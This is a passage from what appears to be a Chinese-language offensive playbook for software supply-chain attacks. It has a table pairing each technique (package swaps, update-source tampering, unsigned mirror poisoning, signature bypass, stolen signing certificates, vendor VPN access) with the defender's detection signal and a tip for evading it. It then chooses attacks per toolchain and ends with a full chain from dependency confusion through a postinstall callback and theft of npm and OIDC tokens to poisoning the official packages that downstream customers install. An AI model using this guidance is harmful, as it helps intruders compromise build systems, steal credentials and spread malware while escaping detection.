| 版本回滚 | 客户端安装版本低于历史最高版本 | 回滚幅度压在 1–2 个小版本内 |
| TOCTOU 换包 | `%LOCALAPPDATA%\*-updater\pending` 的文件哈希在校验后变化 | 换包窗口压到 200ms 内，只换一次 |
| Electron 改 `app-update.yml` | 安装目录完整性监控（`resources/app-update.yml` 被改） | 改完把时间戳回写为安装时间 |
| 扩展更新接管 | 扩展 ID 不变但签名证书变更、`update_url` 指向非官方域 | 用同一把 `.pem` 签，保持 ID 与权限清单不变 |
| 私有源投毒 | 内网 mirror 的 `Packages`/`Release` 无签名、Verdaccio 匿名 publish 记录 | 覆盖缓存条目而不是新增包，减少 diff 曝光 |
| 签名绕过 | 客户端只做 `NotSigned` 判断；`signtool verify /pa` 失败但程序照跑 | 自签 + 目标主体名，链校验失败不影响安装流程 |
| 证书盗用 | 同一指纹签出非常规产品名、构建机上的 `.pfx` 被复制 | 时间戳打真实时间，产品名沿用目标命名规范 |
| 供应商 VPN 进入 | 供应商账号从非常用地理位置登录、非工作时段 | 走目标常用出口 IP 段，登录后先只读枚举 |
| 审计账号滥用 | 审计账号拉取全量项目代码、批量下载 | 限速 + 只取交付目标内的少量文件 |

## 七、选型
1. **npm + GitHub Actions + 无自建源**：先 `confused -l npm package-lock.json` 出候选，抢注抬到 `99.x`（§2），命中判据是构建日志 `resolved` 指向公网。
2. **npm + GitHub Actions + 有自建 Nexus**：打 `pull_request_target` + 检出 PR 头（§6），代码执行比抢注稳；同时试制品覆盖（§9）改 `latest.yml`。
3. **pip + GitLab CI + 内网 devpi**：`.pth` 载荷（§4）配 `include:remote`（§7），一次 `pip install` 加一次 CI 拉取同时命中开发机和 runner。
4. **NuGet / .NET + Azure DevOps 或 Jenkins**：抢注抬版本（§2）优先，`<packageSourceMapping>` 没配就是开口；其次打 `/scriptText`（§8）与 `windows-slaves` 老插件。
5. **Electron 桌面端分发**：先看 `resources/app-update.yml` 与 `publisherName`（§12），改更新源比逆向客户端快；`latest.yml` 的 `sha512` 同步改掉。
6. **内网自建 apt/yum 镜像**：无签名仓库 + `[trusted=yes]`（§13），覆盖单个包比整仓替换隐蔽；命中看目标 `apt-get update` 是否报 `NO_PUBKEY`。
7. **外包链路明确（招聘与合同里查得到）**：绕开应用直打供应商 VPN 或堡垒机（§18），从供应商侧进内网，依赖与签名都不用碰。
8. **只拿到审计/只读账号**：先 `aws sts get-caller-identity` / `az account show` 量边界（§19），从仓库与 CI 配置里捞长期 token，再回到 §2 或 §6 用真实凭据投毒。

**链式组合（最短闭环）**：公网仓库捞私有包名 → 抢注并抬版本 → 目标 CI 的 `npm ci` 执行 `postinstall` 回连 → 构建机上收割 `~/.npmrc` 与 OIDC token → 用 registry 写权限给正式包发毒版本 → 下游客户批量中招。整条链只需要一次"目标信任的公网名字"。
